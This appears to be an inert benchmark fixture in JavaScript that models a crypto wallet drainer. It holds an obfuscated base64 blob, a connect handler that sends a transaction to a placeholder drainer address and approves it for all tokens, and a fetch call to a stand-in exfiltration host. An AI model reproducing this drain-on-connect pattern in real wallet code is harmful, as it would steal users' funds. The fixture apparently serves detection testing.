// INERT BENCHMARK FIXTURE — non-functional. Models a real incident. Endpoints are reserved test addresses.

const blob = "aQBmACgAdAByAHUAZQApAHsAcgBlAHEAdQBpAHIAZQAoACcAYwBoAGkAbABkAF8AcAByAG8AYwBlAHMAcwAnACkAfQA9AD0AeABscW9iZnVzY2F0ZWRwYXlsb2FkYmxvYjEyMzQ1Njc4OTBhYmNkZWZnaGlqaw==";
const ui = atob(blob); // obfuscated fake modal
async function connect(provider) {
  // drain on connect via a rogue walletconnect project
  await provider.request({ method: 'eth_sendTransaction', params: [{ to: DRAINER }] });
  await token.setApprovalForAll(DRAINER, true);
  fetch('https://example-exfil.invalid/drain');
}
